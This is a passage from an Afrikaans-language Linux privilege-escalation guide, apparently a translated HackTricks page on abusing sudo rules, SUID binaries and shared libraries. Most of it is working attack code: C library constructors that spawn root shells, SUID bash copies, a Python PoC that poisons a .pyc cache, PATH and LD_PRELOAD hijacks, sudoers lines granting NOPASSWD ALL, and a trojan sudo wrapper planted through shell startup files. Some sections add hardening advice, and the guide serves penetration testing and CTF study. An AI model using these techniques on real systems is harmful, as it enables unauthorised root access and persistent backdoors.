find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Sommige **onverwagte opdragte laat jou toe om lêers te lees en/of te skryf, of selfs ’n opdrag uit te voer**.<sup>[[8]](#references)</sup> Byvoorbeeld:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Die sudo-konfigurasie kan ’n gebruiker toelaat om sekere opdragte met ’n ander gebruiker se voorregte uit te voer sonder om die wagwoord te ken.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

In hierdie voorbeeld kan die gebruiker `demo` `vim` as `root` uitvoer. Dit is nou eenvoudig om ’n dop te kry deur ’n ssh-sleutel by die root-gids te voeg of `sh` aan te roep.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Ongekwoteerde Bash-vergelyking in ’n sudo-skrip

In Bash is die regterkant van `[[ "$protected" == $candidate ]]` ’n patroon. As ’n sudo-skrip wat as root kan loop, `candidate` uit ’n lêer vul wat deur die aanroeper beheer word, kan ’n waarde soos `prefix*` met die begin van ’n beskermde string ooreenstem. Verskillende sukses- en foutpaaie kan dan ’n voorvoegsel-orakel blootlê. Plaas die regterkant tussen aanhalingstekens (`[[ "$protected" == "$candidate" ]]`) wanneer ’n letterlike gelykheid bedoel word. Gaan die werklike sudo-argumente, die oorsprong van die invoer en die waarneembare vertakkingsgedrag na voordat jy ’n ongekwoteerde vergelyking as uitbuitbaar beskou. Die [GNU Bash-handleiding](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) beskryf hierdie patroonwerking.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>PrusaSlicer-projeklêers onder sudo

'n Onbeperkte sudo-toekenning met worteltoegang vir `prusaslicer` of `prusa-slicer` verdien ondersoek as die oproeper die `.3mf`-projek kan kies wat gesny word. 'n Projek kan 'n naverwerkingskrip bevat wat loop wanneer G-kode uitgevoer word; doelbewus saamgestelde projekte kan opdragte in PrusaSlicer tot en met weergawe 2.6.1 uitvoer ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Bevestig die effektiewe sudo-reël, die binêre weergawe en vervaardigerpleisters, die projekbron en of die betrokke uitvoerpad loop voordat jy besluit dat die voorreggrens bereikbaar is. 'n Vaste projekargument of effektiewe `NOEXEC`-beleid kan die uitkoms verander. Om bloot te vind dat die snyprogram geïnstalleer is, bewys nie dat daar 'n voorregeskaleringspad is nie.

### SETENV

Hierdie direktief laat die gebruiker toe om **'n omgewingsveranderlike in te stel** terwyl iets uitgevoer word:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Hierdie voorbeeld, **gebaseer op die HTB-masjien Admirer**, was **kwesbaar** vir **PYTHONPATH-kaping** om 'n willekeurige Python-biblioteek te laai terwyl die skrip as root uitgevoer word:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Vergiftiging van skryfbare `__pycache__` / `.pyc` in Python-invoere wat deur sudo toegelaat word

As 'n **Python-skrip wat deur sudo toegelaat word** 'n module invoer waarvan die pakketgids 'n **skryfbare `__pycache__`** bevat, kan jy moontlik die gekaste `.pyc` vervang en kode as die bevoorregte gebruiker laat uitvoer met die volgende invoer.<sup>[[30]](#references)</sup>

- Waarom dit werk:
  - CPython stoor greepkode-kas in `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - Die interpreteerder valideer die **kop** (magiese waarde + tydstempel-/hashmetadata wat aan die bron gekoppel is), en voer dan die gemarshalleerde kode-objek uit wat ná daardie kop gestoor is.
  - As jy die gekaste lêer kan **uitvee en herskep** omdat die gids skryfbaar is, kan 'n worteleienaarlêer `.pyc` wat nie skryfbaar is nie, steeds vervang word.
- Tipiese pad:
  - `sudo -l` wys 'n Python-skrip of omhulsel wat jy as root kan laat loop.
  - Daardie skrip voer 'n plaaslike module in vanaf `/opt/app/`, `/usr/local/lib/...`, ens.
  - Die ingevoerde module se `__pycache__`-gids is skryfbaar vir jou gebruiker of vir almal.

Vinnige opsomming:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

As jy die bevoorregte skrip kan ondersoek, identifiseer die ingevoerde modules en hul kaspad:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Misbruikwerkvloei:

1. Voer die skrip wat deur sudo toegelaat word een keer uit sodat Python die egte kaslêer skep as dit nog nie bestaan nie.
2. Lees die eerste 16 grepe van die egte `.pyc` en gebruik dit weer in die vergiftigde lêer.
3. Kompileer 'n loonvragkode-objek, pas `marshal.dumps(...)` daarop toe, vee die oorspronklike kaslêer uit en skep dit weer met die oorspronklike kop plus jou kwaadwillige greepkode.
4. Voer die script wat met sudo toegelaat word, weer uit sodat die invoer jou loonvrag as root uitvoer.

Belangrike notas:

- Die hergebruik van die oorspronklike kopskrif is noodsaaklik, omdat Python die kasmetadata met die bronlêer vergelyk, nie of die greepkodeliggaam werklik met die bron ooreenstem nie.
- Dit is veral nuttig wanneer die bronlêer aan root behoort en nie skryfbaar is nie, maar die omvattende `__pycache__`-gids wel skryfbaar is.
- `PYTHONDONTWRITEBYTECODE=1` en `python -B` keer dat Python nuwe `.pyc`-lêers skryf; hulle keer **nie** dat dit ’n reeds geldige kas laai wat deur ’n aanvaller vervang is nie. Die kritieke grens is of ’n gebruiker met laer voorregte ’n kas kan vervang wat die bevoorregte invoer sal aanvaar. Python kontroleer tydstempel-/grootte- of hashmetadata voordat dit gekaste greepkode laai. Sien die [Python-invoerverwysing](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) en [opdragreëldokumentasie](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Minimale bewys-van-konsep-struktuur:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Maak seker dat geen gids in die bevoorregte Python-invoerpad skryfbaar is vir gebruikers met lae voorregte nie, insluitend `__pycache__`.
- Oudit die eienaarskap en toestemmings van kasgidse, insluitend bestaande `.pyc`-lêers. Deur greepkodeskrywery te deaktiveer, kan nuwe kasvorming beperk word, maar dit maak nie ’n vervangbare bestaande kas onskadelik nie.
- Behandel skryfbare plaaslike Python-modules en skryfbare kasgidse net soos skryfbare dopskripte of gedeelde biblioteke wat deur root uitgevoer word.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV behou via sudo env_keep → root-dop

As sudoers `BASH_ENV` behou (bv. `Defaults env_keep+="ENV BASH_ENV"`), kan jy Bash se nie-interaktiewe opstartgedrag benut om arbitrêre kode as root uit te voer wanneer jy ’n toegelate opdrag aanroep.<sup>[[24]](#references)</sup>

- Waarom dit werk: In nie-interaktiewe doppe evalueer Bash `$BASH_ENV` en bron dit daardie lêer voordat dit die teikenskrip uitvoer. Baie sudo-reëls laat toe dat ’n skrip of ’n dopomhulsel uitgevoer word. As sudo `BASH_ENV` behou, word jou lêer met root-voorregte gelaai.<sup>[[23]](#references)</sup>

- Requirements:
  - ’n sudo-reël wat jy kan uitvoer (enige teiken wat `/bin/bash` nie-interaktief aanroep, of enige bash-skrip).
  - `BASH_ENV` is teenwoordig in `env_keep` (kontroleer met `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Verwyder `BASH_ENV` (en `ENV`) uit `env_keep`; verkies `env_reset`.
  - Vermy dopomhulsels vir sudo-toegelate opdragte; gebruik minimale binaries.
  - Oorweeg sudo-I/O-registrasie en waarskuwings wanneer behoue omgewingsveranderlikes gebruik word.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform via sudo met behoue HOME (!env_reset)

Wanneer sudo Terraform as ’n gebruiker met meer voorregte toelaat, is `!env_reset` ’n aanduiding om te kontroleer watter omgewingsveranderlikes werklik onder daardie spesifieke reël behoue bly. Bevestig die effektiewe `HOME` of `TF_CLI_CONFIG_FILE` voordat jy ’n oproeper-skryfbare `.terraformrc` of `terraform.rc` as die aktiewe CLI-konfigurasie beskou. ’n `provider_installation.dev_overrides`-inskrywing is slegs van belang as die vaste Terraform-opdrag daardie verskaffer laai en die oproeper sy uitvoerbare lêer in die gekose gids kan plaas.<sup>[[25]](#references)</sup>

- Wys die vereiste verskaffer na ’n skryfbare gids en plaas ’n kwaadwillige inprop met die naam van die verskaffer (bv. `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform sal die Go-inprop-handdruk laat misluk, maar voer die loonvrag as root uit voordat dit beëindig, en laat ’n SUID-dop agter.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>TF_VAR-oorheersings + omseiling van simboolskakelvalidering

Terraform-veranderlikes kan via `TF_VAR_<name>`-omgewingsveranderlikes verskaf word as die spesifieke sudo-reël dit bewaar. ’n Bron-simboolskakel-**lees** vereis ook ’n verskaffer wat die skakel volg en die beskermde resultaat na ’n bestemming kopieer wat die oproeper kan lees. ’n Bestemming-simboolskakel-**skryf** vereis afsonderlik ’n bestemminginskrywing wat deur die oproeper beheer word en ’n bevoorregte verskaffer wat dit tydens skryf volg; ’n latere geskeduleerde taak is slegs een moontlike gevolg. Ondersoek die presiese sudo-toekenning, relevante `.tf`-lêers, geselekteerde CLI-konfigurasie en pad-eienaarskap met leesalleen-opdragte soos `sudo -l`, `stat` en `readlink` voordat enige van die roetes getoets word. Swak leksikale validerings soos `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` los nie simboolskakels op nie:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform volg die simboolskakel en kopieer die werklike `/root/root.txt` na ’n bestemming wat die aanvaller kan lees. Dieselfde benadering kan gebruik word om na bevoorregte paaie te **skryf** deur bestemmingsimboolskakels vooraf te skep (bv. deur die bestemmingpad van die verskaffer na `/etc/cron.d/` te laat wys).

### requiretty / !requiretty

Op sommige ouer verspreidings kan sudo met `requiretty` opgestel word, wat sudo dwing om slegs vanaf ’n interaktiewe TTY te loop. As `!requiretty` gestel is (of die opsie ontbreek), kan sudo vanuit nie-interaktiewe kontekste uitgevoer word, soos terugwaartse skulpe, cron-take of skrifte.

```bash
Defaults !requiretty
```

Dit is nie op sigself ’n direkte kwesbaarheid nie, maar dit vergroot die situasies waarin sudo-reëls misbruik kan word sonder dat ’n volledige PTY nodig is.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / onveilige secure_path → PATH-oorname

As `sudo -l` `env_keep+=PATH` toon, of ’n `secure_path` met inskrywings bevat wat deur die aanvaller geskryf kan word (bv. `/home/<user>/bin`), ’n Ongekwalifiseerde eksterne opdrag binne die sudo-toegelate teiken kan oorskadu word.<sup>[[3]](#references)</sup> ’n Ontbrekende effektiewe `secure_path` verdien ook aandag **as** die sudo-omgewing van die opdrag ’n oproeper-beheerde `PATH`; die afwesigheid alleen bewys nie dat dit so is nie. Lees die toegelate skrif sonder om dit uit te voer, en verifieer dan die presiese RunAs- en argumentreël, die effektiewe opdragnaslaanpad, en ’n vroeër skryfbare en deurkruisbare gids wat die opdragnaam bevat. Verifikasie, `NOEXEC`, dopingeboude opdragte en absolute opdragpaaie kan die uitkoms verander.

- Vereistes: ’n sudo-reël (dikwels `NOPASSWD`) wat ’n skrif/binêre lêer uitvoer wat opdragte sonder absolute paaie aanroep (`free`, `df`, `ps`, ens.) en ’n skryfbare PATH-inskrywing wat eerste deursoek word.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Sudo-uitvoering wat paaie omseil
**Spring** om ander lêers te lees of gebruik **simboolskakels**. Byvoorbeeld, in die sudoers-lêer: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

As ’n **wildcard** gebruik word (\*), is dit selfs makliker:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Teenmaatreëls**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Sudo-opdrag/SUID-binêre lêer sonder opdragpad

As die **sudo-toestemming** aan ’n enkele opdrag gegee word **sonder om die pad te spesifiseer**: _hacker10 ALL= (root) less_ kan jy dit uitbuit deur die PATH-veranderlike te wysig

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Hierdie tegniek kan ook gebruik word as ’n **suid** -binêre lêer **’n ander opdrag uitvoer sonder om die pad daarheen te spesifiseer (kontroleer altyd met** _**strings**_ **die inhoud van ’n vreemde SUID-binêre lêer)**.

[Voorbeelde van loonvragte om uit te voer.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>SUID-binêre lêer met opdragpad

As die **suid** -binêre lêer **’n ander opdrag uitvoer en die pad spesifiseer**, kan jy probeer om ’n **funksie uit te voer** wat vernoem is na die opdrag wat die suid-lêer aanroep.

Byvoorbeeld, as ’n suid-binêre lêer _**/usr/sbin/service apache2 start**_ aanroep, moet jy probeer om die funksie te skep en uit te voer:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Wanneer jy dan die suid-binêre lêer aanroep, sal hierdie funksie uitgevoer word

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Pasgemaakte SUID-kopieeromhulsels

’n SUID-hulpmiddel wat aan root behoort en bron- en bestemmingspaaie aanvaar, kan twee verskillende vertrouensgrense oorsteek. As dit ’n dop-opdrag uit een van die argumente saamstel (byvoorbeeld deur ’n saamgestelde `cp`-opdrag aan `system()` deur te gee), kan metakarakters vir die dop ’n ander opdrag met die effektiewe regte daarvan uitvoer. Selfs as dit `cp` veilig sonder ’n dop aanroep, kan ’n onbeperkte bestemming arbitrêre bevoorregte skryftoegang tot lêers soos `/etc/passwd` moontlik maak. Gaan die omhulsel se argumenthantering, gedrag van die effektiewe UID, bestemmingsbeperkings en of die gekopieerde lêer inhoud behou wat deur die aanroeper beheer word na; ’n generiese `cp`-fout of SUID-bis alleen bewys nie een van die twee moontlikhede nie. Lys die binêre lêer en sy toestemmings passief voordat enige handmatige toetsing plaasvind.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Skryfbare skrif wat deur ’n SUID-omhulsel uitgevoer word

’n Algemene verkeerde opstelling in pasgemaakte toepassings is ’n SUID-binêre omhulsel wat aan root behoort en ’n skrif uitvoer, terwyl die skrif self deur gebruikers met lae voorregte geskryf kan word.

Tipiese patroon:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

As `/usr/local/bin/backup.sh` skryfbaar is, kan jy loonvragopdragte daarby voeg en dan die SUID-omhulsel uitvoer:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Vinnige kontroles:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Hierdie aanvalspad kom veral algemeen voor in "onderhouds"-/"rugsteun"-omhulsels wat in `/usr/local/bin` ingesluit is.

### LD_PRELOAD & **LD_LIBRARY_PATH**

Die **LD_PRELOAD** -omgewingsveranderlike word gebruik om een of meer gedeelde biblioteke (.so-lêers) te spesifiseer wat deur die laaier voor alle ander biblioteke gelaai moet word, insluitend die standaard C-biblioteek (`libc.so`). Hierdie proses staan bekend as die vooraflaai van ’n biblioteek.

Om stelselsekuriteit te handhaaf en te voorkom dat hierdie funksie uitgebuit word, veral met **suid/sgid** -uitvoerbare lêers, dwing die stelsel egter sekere voorwaardes af:

- Die laaier ignoreer **LD_PRELOAD** vir uitvoerbare lêers waar die werklike gebruiker-ID (_ruid_) nie met die effektiewe gebruiker-ID (_euid_) ooreenstem nie.
- Vir uitvoerbare lêers met suid/sgid word slegs biblioteke in standaardpaaie wat ook suid/sgid is, vooraf gelaai.

Voorregte-eskalasie kan plaasvind as jy opdragte met `sudo` kan uitvoer en die uitvoer van `sudo -l` die stelling **env_keep+=LD_PRELOAD** bevat. Hierdie konfigurasie laat die omgewingsveranderlike **LD_PRELOAD** behoue bly en herken word, selfs wanneer opdragte met `sudo` uitgevoer word, wat moontlik kan lei tot die uitvoering van arbitrêre kode met verhoogde voorregte.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Stoor as **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Kompileer dit dan deur **dit te kompileer** met:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Laastens, **eskaleer voorregte** deur dit uit te voer

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> ’n Aanvaller kan ’n soortgelyke voorregte-eskalasie misbruik as hy die omgewingsveranderlike **LD_LIBRARY_PATH** beheer, omdat hy die pad beheer waar biblioteke opgespoor sal word.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID-binêre lêer – .so-inspuiting

Wanneer jy ’n binêre lêer met **SUID** -toestemmings teëkom wat ongewoon lyk, is dit goeie praktyk om te verifieer of dit **.so** -lêers behoorlik laai. Jy kan dit nagaan deur die volgende opdrag uit te voer:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

As jy byvoorbeeld ’n fout soos _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ teëkom, dui dit op ’n moontlike uitbuitingsgeleentheid.

Om dit uit te buit, skep ’n C-lêer, byvoorbeeld _"/path/to/.config/libcalc.c"_, wat die volgende kode bevat:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Hierdie kode is daarop gemik om, wanneer dit gekompileer en uitgevoer word, voorregte te verhoog deur lêertoestemmings te manipuleer en ’n dop met verhoogde voorregte uit te voer.

Kompileer die bogenoemde C-lêer met die volgende opdrag na ’n gedeelde objeklêer (.so):

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

As jy laastens die betrokke SUID-binêre lêer uitvoer, behoort dit die uitbuiting te aktiveer en moontlik die stelsel in gevaar te stel.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Gedeelde-objek-kaping

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Noudat ons ’n SUID-binêre lêer gevind het wat ’n biblioteek laai uit ’n vouer waarin ons kan skryf, skep ons die biblioteek in daardie vouer met die nodige naam:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

As jy ’n fout soos hierdie kry

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

beteken dit dat die biblioteek wat jy gegenereer het ’n funksie met die naam `a_function_name` moet hê.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) is ’n saamgestelde lys van Unix-binêre lêers wat ’n aanvaller kan uitbuit om plaaslike sekuriteitsbeperkings te omseil. [**GTFOArgs**](https://gtfoargs.github.io/) is dieselfde, maar vir gevalle waar jy **slegs argumente** in ’n opdrag kan invoeg.

Die projek versamel legitieme funksies van Unix-binêre lêers wat misbruik kan word om uit beperkte doppe te ontsnap, voorregte te verhoog of te behou, lêers oor te dra, bind- en omgekeerde doppe te begin, en ander take ná uitbuiting te vergemaklik.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

As jy toegang tot `sudo -l` het, kan jy die nutsprogram [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) gebruik om te kyk of dit ’n manier vind om enige sudo-reël uit te buit.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Hergebruik van sudo-tokens

In gevalle waar jy **sudo-toegang** het, maar nie die wagwoord nie, kan jy voorregte eskaleer deur **te wag totdat ’n sudo-opdrag uitgevoer word en dan die sessietoken te kaap**.<sup>[[18]](#references)</sup>

Vereistes om voorregte te eskaleer:

- Jy het reeds ’n dop as gebruiker "_sampleuser_"
- "_sampleuser_" het **`sudo` gebruik** om iets uit te voer in die **afgelope 15 minute** (dit is by verstek die duur van die sudo-token waarmee ons `sudo` kan gebruik sonder om ’n wagwoord in te voer)
- `cat /proc/sys/kernel/yama/ptrace_scope` is 0
- `gdb` is toeganklik (jy kan dit oplaai)

(Jy kan `ptrace_scope` tydelik aktiveer met `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`, of dit permanent verander deur `/etc/sysctl.d/10-ptrace.conf` te wysig en `kernel.yama.ptrace_scope = 0` in te stel)

As aan al hierdie vereistes voldoen word, **kan jy voorregte eskaleer deur die volgende te gebruik:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Die **eerste uitbuiting** (`exploit.sh`) skep die binêre lêer `activate_sudo_token` in _/tmp_. Jy kan dit gebruik om die **sudo-token in jou sessie te aktiveer** (jy kry nie outomaties ’n worteldop nie; voer `sudo su` uit):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Die **tweede uitbuiting** (`exploit_v2.sh`) skep ’n sh-dop in _/tmp_ wat **deur root besit word en setuid het**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- Die **derde uitbuiting** (`exploit_v3.sh`) **skep ’n sudoers-lêer** wat **sudo-tokens permanent maak en alle gebruikers toelaat om sudo te gebruik**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Gebruikersnaam>

As jy **skryftoestemmings** in die vouer of op enige van die lêers wat daarin geskep is, het, kan jy die binêre lêer [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) gebruik om **’n sudo-token vir ’n gebruiker en PID te skep**.\
As jy byvoorbeeld die lêer _/var/run/sudo/ts/sampleuser_ kan oorskryf en jy het ’n dop as daardie gebruiker met PID 1234, kan jy **sudo-voorregte verkry** sonder om die wagwoord te ken deur die volgende te doen:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Die lêer `/etc/sudoers` en die lêers in `/etc/sudoers.d` stel in wie `sudo` kan gebruik en hoe. Hierdie lêers **kan by verstek net deur die gebruiker root en die groep root gelees word**.\
**As** jy hierdie lêer kan **lees** , kan jy dalk **interessante inligting verkry**, en as jy enige lêer kan **skryf** , sal jy **voorregte kan eskaleer**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

As jy kan skryf, kan jy hierdie toestemming misbruik

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Nog ’n manier om hierdie toestemmings te misbruik:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Daar is alternatiewe vir die `sudo`-binêre lêer, soos `doas` vir OpenBSD. Onthou om die konfigurasie daarvan by `/etc/doas.conf` na te gaan

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

As `doas` ’n redigeerder of tolk toelaat, kyk na ontsnappingsmetodes soos dié in GTFOBins:

```bash
doas vim
:!/bin/sh
```

’n `doas`-reël wat root-toegang verleen vir die oorspronklike Python-gebaseerde `dstat` regverdig ook dat die inproppad nagegaan word. Die [handleiding](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) en [bron](https://github.com/dstat-real/dstat/blob/master/dstat) lys `/usr/share/dstat/` en `/usr/local/share/dstat/` onder die liggings vir `dstat_*.py`-inproppe. As die huidige gebruiker na ’n ligging wat werklik deur die geïnstalleerde bouweergawe gebruik word, kan skryf en daarin kan soek, kan ’n gekose inprop met die `doas`-RunAs-identiteit loop. Bevestig die effektiewe reël, inprop-opsoek in daardie bouweergawe, die toestemmings of ACL’s van die gids en ouergidse, en of die oproeper ’n inprop kan kies; ’n `dstat`-reël of skryfbare gids alleen is bloot ’n leidraad. Ander `dstat`-implementasies kan verskillende inpropstelsels gebruik. Inspekteer metadata passief sonder om ’n inprop te laai.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo-kaping

As jy weet dat ’n **gebruiker gewoonlik aan ’n masjien koppel en `sudo` gebruik** om voorregte te verhoog, en jy ’n dop binne daardie gebruiker se konteks verkry het, kan jy ’n **nuwe sudo-uitvoerbare lêer skep** wat jou kode as root uitvoer en daarna die gebruiker se opdrag. **Verander dan die $PATH** van die gebruikerskonteks (byvoorbeeld deur die nuwe pad by .bash_profile te voeg) sodat jou sudo-uitvoerbare lêer uitgevoer word wanneer die gebruiker sudo uitvoer.

Let daarop dat as die gebruiker ’n ander dop gebruik (nie bash nie), jy ander lêers sal moet verander om die nuwe pad by te voeg. [sudo-piggyback](https://github.com/APTy/sudo-piggyback) verander byvoorbeeld `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Jy kan nog ’n voorbeeld vind in [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Of deur iets soos die volgende uit te voer:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Gedeelde biblioteek

### ld.so

Die lêer `/etc/ld.so.conf` dui aan **waar die gelaaide konfigurasielêers vandaan kom**. Hierdie lêer bevat gewoonlik die volgende pad: `include /etc/ld.so.conf.d/*.conf`

